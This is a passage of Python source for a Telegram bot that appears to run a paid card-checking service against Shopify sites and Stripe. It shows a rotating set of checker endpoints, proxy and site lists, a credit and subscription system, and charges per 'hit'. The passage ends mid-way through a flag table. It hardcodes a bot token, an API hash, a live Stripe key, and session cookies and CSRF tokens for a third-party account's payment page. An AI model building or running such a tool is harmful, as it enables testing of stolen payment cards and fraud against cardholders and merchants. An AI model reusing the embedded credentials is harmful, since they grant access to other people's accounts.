
import telebot
from telebot import types
from pyrogram import Client, filters
from pyrogram.types import InlineKeyboardMarkup, InlineKeyboardButton, CallbackQuery
from pyrogram.enums import ParseMode
import asyncio
import aiohttp
import os
import random
import urllib.parse
import time
import json
import re
from datetime import datetime, timedelta
import threading
import requests
import traceback
import urllib3
from typing import Optional, List, Dict, Any, Union, Tuple
from collections import defaultdict
import sys
import signal
# ============ التحقق من التشفير ============
try:
    import nacl
    print("✅ PyNaCl installed successfully!")
    print("✅ Pyrogram will use PyNaCl for encryption")
except ImportError:
    print("⚠️ PyNaCl not installed, using fallback")
    print("💡 Run: pip install pynacl")


# منع أي تأخير غير ضروري
sys.setrecursionlimit(1000000)

# تقليل وقت بدء التشغيل
print("⚡ Fast start mode enabled...")

# ============ SPEED OPTIMIZATIONS ============
try:
    from fast_bot import apply_fast_optimizations
    apply_fast_optimizations()
except ImportError:
    pass
except Exception as e:
    print(f"⚠️ Fast bot error: {e}")
# ============================================

def log_error(error: Exception, context: str = ""):
    try:
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        error_trace = traceback.format_exc()
        with open(ERROR_LOG_FILE, 'a', encoding='utf-8') as f:
            f.write(f"\n{'='*60}\n")
            f.write(f"[{timestamp}] - {context}\n")
            f.write(f"Error: {str(error)}\n")
            f.write(f"Traceback:\n{error_trace}\n")
            f.write(f"{'='*60}\n")
    except:
        pass

def global_exception_handler(exc_type, exc_value, exc_traceback):
    if issubclass(exc_type, KeyboardInterrupt):
        sys.__excepthook__(exc_type, exc_value, exc_traceback)
        return
    log_error(exc_value, "Uncaught Exception")
    print(f"⚠️ Error caught: {exc_type.__name__}: {exc_value}")

sys.excepthook = global_exception_handler

API_ID = 34599112
API_HASH = '2adf2cd8837cfc6eeddbb380f226e4bd'
BOT_TOKEN = '8795166524:AAEz-vHBZEIYcckwJpw5JaBs3Wyut8YtAhQ'
ADMIN_ID = [5621614605]

CHECKER_APIS = [
    'http://72.61.178.178:8002/3ltz-xK9qPm2r',
    'http://72.61.178.178:8001/3ltz-xK9qPm2r',
    'http://187.124.38.173:8002/3ltz-xK9qPm2r',
]

API_CONFIG = {
    'timeout': 20,       
    'retries': 1,          
    'rotate': True,
    'fallback': True,
    'max_fails': 3,         
    'recovery_time': 10, 
}

STRIPE_KEY = "pk_live_ECdoUHKMCDhZOSh2bJLLfBGa"
STRIPE_API_URL = "https://api.stripe.com/v1/payment_methods"
STRIPE_SAVE_URL = "https://www.pythonanywhere.com/user/Venom246810/account/stripe_save_payment_details"

STRIPE_HEADERS = {
    'accept': 'application/json',
    'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
    'content-type': 'application/x-www-form-urlencoded',
    'origin': 'https://js.stripe.com',
    'priority': 'u=1, i',
    'referer': 'https://js.stripe.com/',
    'sec-ch-ua': '"Not;A=Brand";v="8", "Chromium";v="150", "Google Chrome";v="150"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-site',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36',
}

SAVE_HEADERS = {
    'Accept': 'application/json',
    'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
    'Connection': 'keep-alive',
    'Content-Type': 'application/json',
    'Origin': 'https://www.pythonanywhere.com',
    'Referer': 'https://www.pythonanywhere.com/user/Venom246810/account/stripe_enter_card_data',
    'Sec-Fetch-Dest': 'empty',
    'Sec-Fetch-Mode': 'cors',
    'Sec-Fetch-Site': 'same-origin',
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36',
    'X-CSRFToken': 'M8AzI4FdAcA4uWvTa733PO6R7a8dGbfAx3C9lAju04ZxXqGWb6FiWZFP7PengKh0',
    'sec-ch-ua': '"Not;A=Brand";v="8", "Chromium";v="150", "Google Chrome";v="150"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
}

COOKIES = {
    'cookie_warning_seen': 'True',
    '_ga': 'GA1.1.1054363619.1773059277',
    '__stripe_mid': '683b3671-94ef-4e12-b37c-5ef56eda5702677d8f',
    'csrftoken': 'zxIDvqYHMlRFofCfcRIP5r1EnUfYDiq6ksKd8WCYcdg8RJNidQk4cCACnzl8dRsw',
    'sessionid': 'ev3ftkwgq5fk96b2n5kgfjs71kfuiqyt',
    '__stripe_sid': '3b498c61-c366-4cfa-a17f-3a818a39215d4dfc8c',
    '_ga_DHJF51F24N': 'GS2.1.s1783945946$o4$g1$t1783946009$j57$l0$h0',
}

WELCOME_VIDEO_URL = ""
WELCOME_VIDEO_FILE_ID = ""

VIDEO_SETTINGS = {
    'show_on_start': True,
    'show_on_welcome': True,
    'auto_play': True,
    'loop': False,
    'mute': False,
    'width': 480,
    'height': 720,
}

DEFAULT_CREDITS = 1500
CHARGE_COST = 1
HIT_CHARGE_COST = 3

MAX_CONCURRENT_CHECKS = 30
RETRY_DELAY = 0.1
CHECK_TIMEOUT = 20 
MAX_RETRIES = 7
BATCH_SIZE = 50
PROGRESS_UPDATE_INTERVAL = 2

PREMIUM_USERS_FILE = "premium_users.txt"
SITES_FILE = 'sites.txt'
PROXY_FILE = 'proxy.txt'
PRICE_FILTERS_FILE = "price_filters.json"
SITES_WITH_PRICE_FILE = "sites_price.json"
KEYS_FILE = "keys.json"
HITS_CHANNEL_ID = 0
CREDITS_FILE = "credits.json"
MEMBERS_FILE = "members.json"
SUBSCRIPTIONS_FILE = "subscriptions.json"
VIDEO_CONFIG_FILE = "video_config.json"

tele_bot = telebot.TeleBot(BOT_TOKEN, parse_mode='HTML', num_threads=150)

pyro_app = Client(
    "shopify_bot",
    api_id=API_ID,
    api_hash=API_HASH,
    bot_token=BOT_TOKEN,
    workers=200,
    parse_mode=ParseMode.HTML,
    max_concurrent_transmissions=100,
    sleep_threshold=60
)

PRELOADED_DATA = {
    'sites': [],
    'proxies': [],
    'premium_users': [],
    'credits': {},
    'subscriptions': {},
    'members': {},
    'filters': {},
    'keys': {},
    'last_update': 0
}

CACHE_LOCK = threading.Lock()
PRELOAD_INTERVAL = 30

def preload_all_data():
    try:
        with CACHE_LOCK:
            print("🔄 Preloading data...")
            PRELOADED_DATA['sites'] = load_sites()
            PRELOADED_DATA['proxies'] = load_proxies()
            PRELOADED_DATA['premium_users'] = load_premium_users()
            PRELOADED_DATA['credits'] = load_credits()
            PRELOADED_DATA['subscriptions'] = load_subscriptions()
            PRELOADED_DATA['members'] = load_members()
            try:
                PRELOADED_DATA['filters'] = asyncio.run(load_price_filters())
            except:
                PRELOADED_DATA['filters'] = {}
            try:
                PRELOADED_DATA['keys'] = asyncio.run(load_keys())
            except:
                PRELOADED_DATA['keys'] = {}
            PRELOADED_DATA['last_update'] = time.time()
            print("✅ All data preloaded!")
            return True
    except Exception as e:
        log_error(e, "preload_all_data")
        return False

def refresh_cached_data():
    while True:
        time.sleep(PRELOAD_INTERVAL)
        try:
            with CACHE_LOCK:
                PRELOADED_DATA['sites'] = load_sites()
                PRELOADED_DATA['proxies'] = load_proxies()
                PRELOADED_DATA['premium_users'] = load_premium_users()
                PRELOADED_DATA['credits'] = load_credits()
                PRELOADED_DATA['subscriptions'] = load_subscriptions()
                PRELOADED_DATA['members'] = load_members()
                PRELOADED_DATA['last_update'] = time.time()
        except Exception as e:
            log_error(e, "refresh_cached_data")

def get_cached_sites():
    with CACHE_LOCK:
        return PRELOADED_DATA['sites'] if PRELOADED_DATA['sites'] else load_sites()

def get_cached_proxies():
    with CACHE_LOCK:
        return PRELOADED_DATA['proxies'] if PRELOADED_DATA['proxies'] else load_proxies()

def get_cached_premium_users():
    with CACHE_LOCK:
        return PRELOADED_DATA['premium_users'] if PRELOADED_DATA['premium_users'] else load_premium_users()

def get_cached_credits():
    with CACHE_LOCK:
        return PRELOADED_DATA['credits'] if PRELOADED_DATA['credits'] else load_credits()

def is_premium_fast(user_id):
    return str(user_id) in get_cached_premium_users()

def get_user_credits_fast(user_id):
    credits_data = get_cached_credits()
    return credits_data.get(str(user_id), 0)

def is_registered_fast(user_id: int) -> bool:
    members = PRELOADED_DATA['members']
    return str(user_id) in members

def add_member_fast(user_id: int, username: str = None, first_name: str = None):
    user_id_str = str(user_id)
    with CACHE_LOCK:
        if user_id_str not in PRELOADED_DATA['members']:
            PRELOADED_DATA['members'][user_id_str] = {
                "user_id": user_id,
                "username": username or "",
                "first_name": first_name or "",
                "join_date": datetime.now().isoformat(),
                "last_active": datetime.now().isoformat()
            }
            threading.Thread(target=save_members, args=(PRELOADED_DATA['members'],)).start()
            return True
        else:
            PRELOADED_DATA['members'][user_id_str]["last_active"] = datetime.now().isoformat()
            return False

def safe_edit(chat_id, msg_id, text, **kwargs):
    if not msg_id or not text:
        return None
    if not text or text.strip() == "":
        text = "⚠️ No content available"
    try:
        return tele_bot.edit_message_text(text, chat_id, msg_id, **kwargs)
    except Exception as e:
        error = str(e).lower()
        ignore_errors = [
            'message to edit not found',
            'message is not modified',
            'there is no text',
            'bad request: message to edit not found',
            'bad request: there is no text'
        ]
        for ignore in ignore_errors:
            if ignore in error:
                return None
        if "retry after" in error:
            try:
                wait = int(error.split("retry after ")[1].split()[0]) + 1
                time.sleep(wait)
                return tele_bot.edit_message_text(text, chat_id, msg_id, **kwargs)
            except:
                pass
        try:
            return tele_bot.send_message(chat_id, text, **kwargs)
        except:
            pass
        return None

def safe_edit_or_send(chat_id, msg_id, text, **kwargs):
    result = safe_edit(chat_id, msg_id, text, **kwargs)
    if result is None:
        try:
            return tele_bot.send_message(chat_id, text, **kwargs)
        except:
            return None
    return result

def safe_answer_callback(call, text, show_alert=False):
    if not call:
        return
    if isinstance(call, str):
        try:
            tele_bot.answer_callback_query(call, text, show_alert=show_alert)
        except Exception as e:
            log_error(e, "safe_answer_callback (string)")
        return
    if not hasattr(call, 'id') or not call.id:
        return
    try:
        tele_bot.answer_callback_query(call.id, text, show_alert=show_alert)
    except Exception as e:
        error = str(e).lower()
        ignore_errors = [
            'query is too old',
            'timeout expired',
            'query id is invalid',
            'callback query not found'
        ]
        for ignore in ignore_errors:
            if ignore in error:
                return
        log_error(e, "safe_answer_callback")

def safe_send_message(chat_id, text, **kwargs):
    try:
        return tele_bot.send_message(chat_id, text, **kwargs)
    except Exception as e:
        log_error(e, "safe_send_message")
        return None

class APIManager:
    def __init__(self):
        self.apis = CHECKER_APIS.copy()
        self.api_stats = {}
        self.current_index = 0
        self.lock = threading.Lock()
        for api in self.apis:
            self.api_stats[api] = {
                'success': 0,
                'fail': 0,
                'avg_time': 5.0,
                'last_used': 0,
                'alive': True,
                'fail_count': 0,
                'last_fail_time': 0,
                'consecutive_fails': 0
            }
        print(f"✅ Loaded {len(self.apis)} APIs:")
        for api in self.apis:
            print(f"   - {api}")
    
    def get_best_api(self) -> str:
        with self.lock:
            now = time.time()
            alive_apis = []
            for api in self.apis:
                stats = self.api_stats[api]
                if not stats['alive']:
                    if now - stats['last_fail_time'] > API_CONFIG['recovery_time']:
                        stats['alive'] = True
                        stats['fail_count'] = 0
                        stats['consecutive_fails'] = 0
                        alive_apis.append(api)
                else:
                    alive_apis.append(api)
            if not alive_apis:
                for api in self.apis:
                    self.api_stats[api]['alive'] = True
                    self.api_stats[api]['fail_count'] = 0
                alive_apis = self.apis.copy()
            if API_CONFIG.get('rotate', True):
                api = alive_apis[self.current_index % len(alive_apis)]
                self.current_index += 1
                return api
            else:
                fastest = min(alive_apis, key=lambda x: self.api_stats[x]['avg_time'])
                return fastest
    
    def mark_success(self, api: str, response_time: float):
        with self.lock:
            if api in self.api_stats:
                stats = self.api_stats[api]
                stats['success'] += 1
                stats['fail_count'] = 0
                stats['consecutive_fails'] = 0
                stats['alive'] = True
                stats['avg_time'] = (stats['avg_time'] * 0.7) + (response_time * 0.3)
                stats['last_used'] = time.time()
    
    def mark_fail(self, api: str):
        with self.lock:
            if api in self.api_stats:
                stats = self.api_stats[api]
                stats['fail'] += 1
                stats['fail_count'] += 1
                stats['consecutive_fails'] += 1
                stats['last_fail_time'] = time.time()
                if stats['consecutive_fails'] >= API_CONFIG['max_fails']:
                    stats['alive'] = False
                    print(f"⚠️ API {api} marked as DEAD")
    
    def get_stats(self) -> Dict:
        stats = {}
        for api, data in self.api_stats.items():
            stats[api] = {
                'success': data['success'],
                'fail': data['fail'],
                'avg_time': f"{data['avg_time']:.2f}s",
                'alive': '✅' if data['alive'] else '❌'
            }
        return stats

api_manager = APIManager()

def load_video_config():
    global WELCOME_VIDEO_FILE_ID
    try:
        if os.path.exists(VIDEO_CONFIG_FILE):
            with open(VIDEO_CONFIG_FILE, 'r', encoding='utf-8') as f:
                config = json.load(f)
                WELCOME_VIDEO_FILE_ID = config.get('file_id', '')
                if WELCOME_VIDEO_FILE_ID:
                    print("✅ Loaded saved video")
    except Exception as e:
        log_error(e, "load_video_config")

load_video_config()

def send_video(chat_id, video_url=None, file_id=None, caption=None, **kwargs):
    max_retries = 2
    for attempt in range(max_retries):
        try:
            if not video_url and not file_id and WELCOME_VIDEO_FILE_ID:
                file_id = WELCOME_VIDEO_FILE_ID
            if file_id:
                return tele_bot.send_video(
                    chat_id,
                    file_id,
                    caption=caption,
                    supports_streaming=True,
                    **kwargs
                )
            elif video_url:
                return tele_bot.send_video(
                    chat_id,
                    video_url,
                    caption=caption,
                    supports_streaming=True,
                    **kwargs
                )
            else:
                return tele_bot.send_message(chat_id, caption or "📹 No video available")
        except Exception as e:
            log_error(e, f"send_video attempt {attempt}")
            if "retry after" in str(e).lower():
                wait = int(str(e).split("retry after ")[1].split()[0]) + 1
                time.sleep(wait)
            else:
                time.sleep(attempt + 1)
    return None

def send_video_with_keyboard(chat_id, video_url=None, caption=None, keyboard=None):
    try:
        if video_url or WELCOME_VIDEO_FILE_ID:
            return tele_bot.send_video(
                chat_id,
                video_url or WELCOME_VIDEO_FILE_ID,
                caption=caption,
                reply_markup=keyboard,
                supports_streaming=True,
                width=VIDEO_SETTINGS.get('width', 480),
                height=VIDEO_SETTINGS.get('height', 720)
            )
        else:
            return tele_bot.send_message(chat_id, caption or "📹 No video available", reply_markup=keyboard)
    except Exception as e:
        log_error(e, "send_video_with_keyboard")
        return None

# ============ RATE LIMITER سريع جداً ============
user_last_command = defaultdict(float)
user_command_count = defaultdict(int)
user_reset_time = defaultdict(float)
rate_limit_lock = threading.Lock()

def check_rate_limit(user_id: int) -> tuple:
    """نسخة سريعة جداً من Rate Limiter"""
    if user_id in ADMIN_ID:
        return True, ""
    with rate_limit_lock:
        now = time.time()
        if now - user_reset_time[user_id] > 60:
            user_command_count[user_id] = 0
            user_reset_time[user_id] = now
        # زيادة الحد إلى 100 أمر في الدقيقة
        if user_command_count[user_id] >= 100:
            wait_time = 60 - (now - user_reset_time[user_id])
            return False, f"⏳ Too many commands! Try again in {int(wait_time)}s"
        # تقليل التأخير من 0.3 إلى 0.01
        if now - user_last_command[user_id] < 0.01:
            wait_time = 0.01 - (now - user_last_command[user_id])
            return False, f"⏳ Please wait {wait_time:.1f}s"
        user_last_command[user_id] = now
        user_command_count[user_id] += 1
        return True, ""

def safe_handler(func):
    """نسخة سريعة من الـ Handler"""
    def wrapper(message, *args, **kwargs):
        try:
            user_id = message.from_user.id if message.from_user else 0
            allowed, msg = check_rate_limit(user_id)
            if not allowed:
                tele_bot.reply_to(message, msg, parse_mode='html')
                return
            # تنفيذ الأمر فوراً
            return func(message, *args, **kwargs)
        except Exception as e:
            log_error(e, f"handler {func.__name__}")
            try:
                tele_bot.reply_to(message, "⚠️ Error", parse_mode='html')
            except:
                pass
            return None
    return wrapper

active_sessions = {}
TEMP_FILE_DATA = {}
SHOPIFY_SESSION_RESULTS = {}
COLLECT_DATA = {}
MERGE_DATA = {}
CREDIT_CACHE = {}
CREDIT_CACHE_LOCK = threading.Lock()
LAST_CACHE_UPDATE = {}
session = None
_session_lock = asyncio.Lock()
loop = asyncio.new_event_loop()
asyncio.set_event_loop(loop)

def run_async(coro):
    return loop.run_until_complete(coro)

async def get_session():
    global session
    async with _session_lock:
        if session is None or session.closed:
            timeout = aiohttp.ClientTimeout(total=CHECK_TIMEOUT, connect=10)
            connector = aiohttp.TCPConnector(
                limit=500,
                limit_per_host=200,
                ttl_dns_cache=60,
                enable_cleanup_closed=True,
                force_close=False
            )
            session = aiohttp.ClientSession(connector=connector, timeout=timeout)
        return session

async def close_session():
    global session
    if session is not None and not session.closed:
        await session.close()
        session = None

def load_members() -> Dict:
    if not os.path.exists(MEMBERS_FILE):
        return {}
    try:
        with open(MEMBERS_FILE, 'r', encoding='utf-8') as f:
            return json.load(f)
    except:
        return {}

def save_members(members_data: Dict):
    try:
        with open(MEMBERS_FILE, 'w', encoding='utf-8') as f:
            json.dump(members_data, f, indent=4, ensure_ascii=False)
    except Exception as e:
        log_error(e, "save_members")

def add_member(user_id: int, username: str = None, first_name: str = None):
    members = load_members()
    user_id_str = str(user_id)
    if user_id_str not in members:
        members[user_id_str] = {
            "user_id": user_id,
            "username": username or "",
            "first_name": first_name or "",
            "join_date": datetime.now().isoformat(),
            "last_active": datetime.now().isoformat()
        }
        save_members(members)
        return True
    else:
        members[user_id_str]["last_active"] = datetime.now().isoformat()
        if username:
            members[user_id_str]["username"] = username
        if first_name:
            members[user_id_str]["first_name"] = first_name
        save_members(members)
        return False

def is_registered(user_id: int) -> bool:
    members = load_members()
    return str(user_id) in members

def register_user(user_id: int, username: str = None, first_name: str = None) -> bool:
    members = load_members()
    user_id_str = str(user_id)
    if user_id_str in members:
        return False
    members[user_id_str] = {
        "user_id": user_id,
        "username": username or "",
        "first_name": first_name or "",
        "join_date": datetime.now().isoformat(),
        "last_active": datetime.now().isoformat()
    }
    save_members(members)
    return True

def load_credits() -> Dict:
    if not os.path.exists(CREDITS_FILE):
        return {}
    try:
        with open(CREDITS_FILE, 'r', encoding='utf-8') as f:
            return json.load(f)
    except:
        return {}

def save_credits(credits_data: Dict):
    try:
        with open(CREDITS_FILE, 'w', encoding='utf-8') as f:
            json.dump(credits_data, f, indent=4)
    except Exception as e:
        log_error(e, "save_credits")

def get_user_credits(user_id: int) -> int:
    with CREDIT_CACHE_LOCK:
        user_id_str = str(user_id)
        if user_id_str in CREDIT_CACHE:
            if user_id_str in LAST_CACHE_UPDATE:
                if (datetime.now() - LAST_CACHE_UPDATE[user_id_str]).seconds < 30:
                    return CREDIT_CACHE[user_id_str]
        credits_data = load_credits()
        balance = credits_data.get(user_id_str, 0)
        CREDIT_CACHE[user_id_str] = balance
        LAST_CACHE_UPDATE[user_id_str] = datetime.now()
        return balance

def set_user_credits(user_id: int, amount: int):
    with CREDIT_CACHE_LOCK:
        user_id_str = str(user_id)
        credits_data = load_credits()
        credits_data[user_id_str] = amount
        save_credits(credits_data)
        CREDIT_CACHE[user_id_str] = amount
        LAST_CACHE_UPDATE[user_id_str] = datetime.now()

def add_user_credits(user_id: int, amount: int) -> int:
    current = get_user_credits(user_id)
    new_balance = current + amount
    set_user_credits(user_id, new_balance)
    return new_balance

def deduct_user_credits(user_id: int, amount: int) -> tuple:
    if has_unlimited_access(user_id):
        return (True, 0, "✅ Unlimited Access")
    current = get_user_credits(user_id)
    if current < amount:
        return (False, current, f"❌ Insufficient credits! You have {current}, need {amount}.")
    new_balance = current - amount
    set_user_credits(user_id, new_balance)
    return (True, new_balance, f"✅ Deducted {amount} credit(s). Remaining: {new_balance}")

def initialize_user(user_id: int) -> int:
    current = get_user_credits(user_id)
    if current == 0:
        add_user_credits(user_id, DEFAULT_CREDITS)
        return DEFAULT_CREDITS
    return current

PLANS = {
    "daily": {"name": "🎯 Daily Plan", "days": 1},
    "weekly": {"name": "📅 Weekly Plan", "days": 7},
    "monthly": {"name": "📆 Monthly Plan", "days": 30}
}

def load_subscriptions() -> Dict:
    if not os.path.exists(SUBSCRIPTIONS_FILE):
        return {}
    try:
        with open(SUBSCRIPTIONS_FILE, 'r', encoding='utf-8') as f:
            return json.load(f)
    except:
        return {}

def save_subscriptions(data: Dict):
    try:
        with open(SUBSCRIPTIONS_FILE, 'w', encoding='utf-8') as f:
            json.dump(data, f, indent=4)
    except Exception as e:
        log_error(e, "save_subscriptions")

def get_user_subscription(user_id: int) -> Optional[Dict]:
    subs = load_subscriptions()
    user_id_str = str(user_id)
    if user_id_str not in subs:
        return None
    sub_data = subs[user_id_str]
    expiry = datetime.fromisoformat(sub_data['expiry'])
    if datetime.now() > expiry:
        del subs[user_id_str]
        save_subscriptions(subs)
        return None
    return sub_data

def has_unlimited_access(user_id: int) -> bool:
    sub = get_user_subscription(user_id)
    return sub is not None

def activate_subscription(user_id: int, plan_key: str, days: int) -> bool:
    if plan_key not in PLANS:
        return False
    plan = PLANS[plan_key]
    subs = load_subscriptions()
    user_id_str = str(user_id)
    expiry = datetime.now() + timedelta(days=days)
    subs[user_id_str] = {
        "plan": plan_key,
        "plan_name": plan['name'],
        "started": datetime.now().isoformat(),
        "expiry": expiry.isoformat(),
        "days": days
    }
    save_subscriptions(subs)
    return True

def remove_subscription(user_id: int) -> bool:
    subs = load_subscriptions()
    user_id_str = str(user_id)
    if user_id_str not in subs:
        return False
    del subs[user_id_str]
    save_subscriptions(subs)
    return True
# الأكواد المخصصة للإيموجيات
EMOJI_CODES = {
    "💎": "5343636681473935403",
    "✅": "6284909035321824602",
    "⚠️": "4915853119839011973",
    "🛑": "6271674836628541366",
    "💳": "5447453226498552490",
    "📊": "5445146408153806223",
    "💰": "5116648080787112958",
    "🔥": "5222148368955877900",
    "⚡": "5219943216781995020",
    "📝": "5343649643685240676",
    "🌐": "5447602197439218445",
    "📦": "5303102515301083665",
    "📋": "4904936030232117798",
    "⏳": "5258113901106580375",
    "🚀": "4904936030232117798",
    "💡": "5301275719681190738",
    "📈": "5134457377428341766",
    "🔢": "5444931419270839381",
    "🔌": "5120722716260828125",
    "⭐️": "5172716095697584957",
    "🆓": "5406756500108501710",
    "🔑": "6266995104687330978",
    "🔍": "5258396243666681152",
    "⏱️": "5343927661213279013",
    "💥": "5122933683820430249",
    "🆔": "5447311106030726740",
    "👤": "5445174334031166029",
    "📅": "5343927661213279013",
    "🔄": "5454245266305604993",
    "🏦": "5445408306669582934",
    "🥰": "5444931419270839381",
    "😱": "5447181973544008180",
    "🔷": "5258024802010026053",
    "🔐": "5454386656628991407",
    "📆": "5343927661213279013",
    "👥": "5454371323595744068",
    "🥕": "5447653032672129347",
    "➡️": "5445350109862720603",
    "🦉": "5123344136665039833",
    "🍑": "5445408306669582934",
    "💪": "5305622454218024328",
    "🌝": "5341684837881235158",
    "📁": "5444908424015934570",
    "ℹ️": "5289930378885214069",
    "💀": "5231338559587257737",
    "📢": "5116445341150872576",
    "🔘": "5219901967916084166",
    "🔗": "5447479640547428304",
    "👇": "5122933683820430249",
    "📌": "5447187153274567373",
    "🍳": "5305622454218024328",
    "💸": "5283232570660634549",
    "🎉": "5172632227871196306",
    "🎁": "5283031441637148958",
    "🔓": "5990103579636014511",
    "🚫": "5116151848855667552",
    "🛒": "5447319442562251569",
    "🔧": "4904936030232117798",
    "⛔️": "5275969776668134187",
    "🥲": "4904468402782864209",
    "☠️": "5231338559587257737",
    "🛡️": "5219672809936006424",
    "📸": "5445344161333015312",
    "💬": "5447510826304959724",
    "😺": "5118590136149345664",
    "🌍": "5303440357428586778",
    "🔹": "5429436388447655367",
    "📹": "5445158077579952110",
    "📡": "5447448489149625830",
    "🌟": "5310224206732996002",
    "📍": "5447187153274567373",
    "😇": "6321225560789877992",
    "👌": "5445350109862720603",
    "⭐": "6267298050205553492",
    "🍭": "6267152480878990865",
    "♙": "5258023599419171861",
    "⛔": "4918014360267260850",
    "📥": "5350747347724810871",
    "💵": "5350711759625795085",
    "🏷️": "5436285465420383204",
    "📂": "5444908424015934570",
    "🛠️": "5348239232852836489",
    "📄": "5323538339062628165",
    "🤖": "5819078828017849357",
    "🆕": "6269421275878265370",
    "🎬": "5375464961822695044",
}

PREMIUM_EMOJI_IDS = {
    "✅": "6284909035321824602", "❌": "6285270920676250979", "🔥": "5222148368955877900",
    "⚡": "5219943216781995020", "💳": "5447453226498552490", "💠": "5870498447068502918",
    "📝": "5343649643685240676", "🌐": "5447602197439218445", "📊": "5445146408153806223",
    "📦": "5303102515301083665", "📋": "4904936030232117798", "⏳": "5258113901106580375",
    "🚀": "4904936030232117798", "⚠️": "4915853119839011973", "💎": "5343636681473935403",
    "👋": "5134476056241112076", "💡": "5301275719681190738", "📈": "5134457377428341766",
    "🔢": "5444931419270839381", "🔌": "5120722716260828125", "⭐️": "5172716095697584957",
    "🆓": "5406756500108501710", "🔑": "6266995104687330978", "🔍": "5258396243666681152",
    "⏱️": "5343927661213279013", "💥": "5122933683820430249", "🆔": "5447311106030726740",
    "👤": "5445174334031166029", "📅": "5343927661213279013", "🔄": "5454245266305604993",
    "🏦": "5445408306669582934", "🥰": "5444931419270839381", "😱": "5447181973544008180",
    "🔷": "5258024802010026053", "🔐": "5454386656628991407", "📆": "5343927661213279013",
    "👥": "5454371323595744068", "🥕": "5447653032672129347", "➡️": "5445350109862720603",
    "🦉": "5123344136665039833", "🍑": "5445408306669582934", "💪": "5305622454218024328",
    "🌝": "5341684837881235158", "📁": "5444908424015934570", "ℹ️": "5289930378885214069",
    "💀": "5231338559587257737", "📢": "5116445341150872576", "💰": "5116648080787112958",
    "🔘": "5219901967916084166", "🔗": "5447479640547428304", "👇": "5122933683820430249",
    "📌": "5447187153274567373", "🍳": "5305622454218024328", "💸": "5283232570660634549",
    "🎉": "5172632227871196306", "🎁": "5283031441637148958", "🔓": "5990103579636014511",
    "🚫": "5116151848855667552", "🛒": "5447319442562251569", "🔧": "4904936030232117798",
    "⛔️": "5275969776668134187", "🥲": "4904468402782864209", "☠️": "5231338559587257737",
    "🛡️": "5219672809936006424", "📸": "5445344161333015312", "💬": "5447510826304959724",
    "😺": "5118590136149345664", "🌍": "5303440357428586778", "🔹": "5429436388447655367",
    "📹": "5445158077579952110", "📡": "5447448489149625830", "🌟": "5310224206732996002",
    "📍": "5447187153274567373", "😇": "6321225560789877992", "👌": "5445350109862720603",
    "⭐": "6267298050205553492", "🍭": "6267152480878990865", "♙": "5258023599419171861",
    "⛔": "4918014360267260850", "📥": "5350747347724810871", "💵": "5350711759625795085",
    "🏷️": "5436285465420383204", "📂": "5444908424015934570", "🛠️": "5348239232852836489",
    "📄": "5323538339062628165", "🛑": "6271674836628541366", "🤖": "5819078828017849357",
    "🆕": "6269421275878265370", "🎬": "5375464961822695044"
}

def premium_emoji(text: str) -> str:
    if not text:
        return text
    result = text
    for emoji, emoji_id in PREMIUM_EMOJI_IDS.items():
        result = result.replace(emoji, f'<tg-emoji emoji-id="{emoji_id}">{emoji}</tg-emoji>')
    return result

FLAGS = {
    'AD': '🇦🇩', 'AE': '🇦🇪', 'AF': '🇦🇫', 'AG': '🇦🇬', 'AI': '🇦🇮',
    'AL': '🇦🇱', 'AM': '🇦🇲', 'AO': '🇦🇴', 'AQ': '🇦🇶', 'AR': '🇦🇷',
    'AS': '🇦🇸', 'AT': '🇦🇹', 'AU': '🇦🇺', 'AW': '🇦🇼', 'AX': '🇦🇽',
    'AZ': '🇦🇿', 'BA': '🇧🇦', 'BB': '🇧🇧', 'BD': '🇧🇩', 'BE': '🇧🇪',
    'BF': '🇧🇫', 'BG': '🇧🇬', 'BH': '🇧🇭', 'BI': '🇧🇮', 'BJ': '🇧🇯',
    'BL': '🇧🇱', 'BM': '🇧🇲', 'BN': '🇧🇳', 'BO': '🇧🇴', 'BQ': '🇧🇶',
    'BR': '🇧🇷', 'BS': '🇧🇸', 'BT': '🇧🇹', 'BV': '🇧🇻', 'BW': '🇧🇼',
    'BY': '🇧🇾', 'BZ': '🇧🇿', 'CA': '🇨🇦', 'CC': '🇨🇨', 'CD': '🇨🇩',
    'CF': '🇨🇫', 'CG': '🇨🇬', 'CH': '🇨🇭', 'CI': '🇨🇮', 'CK': '🇨🇰',
    'CL': '🇨🇱', 'CM': '🇨🇲', 'CN': '🇨🇳', 'CO': '🇨🇴', 'CR': '🇨🇷',
    'CU': '🇨🇺', 'CV': '🇨🇻', 'CW': '🇨🇼', 'CX': '🇨🇽', 'CY': '🇨🇾',
    'CZ': '🇨🇿', 'DE': '🇩🇪', 'DJ': '🇩🇯', 'DK': '🇩🇰', 'DM': '🇩🇲',
    'DO': '🇩🇴', 'DZ': '🇩🇿', 'EC': '🇪🇨', 'EE': '🇪🇪', 'EG': '🇪🇬',
    'EH': '🇪🇭', 'ER': '🇪🇷', 'ES': '🇪🇸', 'ET': '🇪🇹', 'FI': '🇫🇮',
    'FJ': '🇫🇯', 'FK': '🇫🇰', 'FM': '🇫🇲', 'FO': '🇫🇴', 'FR': '🇫🇷',
    'GA': '🇬🇦', 'GB': '🇬🇧', 'GD': '🇬🇩', 'GE': '🇬🇪', 'GF': '🇬🇫',
    'GG': '🇬🇬', 'GH': '🇬🇭', 'GI': '🇬🇮', 'GL': '🇬🇱', 'GM': '🇬🇲',
    'GN': '🇬🇳', 'GP': '🇬🇵', 'GQ': '🇬🇶', 'GR': '🇬🇷', 'GS': '🇬🇸',
    'GT': '🇬🇹', 'GU': '🇬🇺', 'GW': '🇬🇼', 'GY': '🇬🇾', 'HK': '🇭🇰',
    'HM': '🇭🇲', 'HN': '🇭🇳', 'HR': '🇭🇷', 'HT': '🇭🇹', 'HU': '🇭🇺',
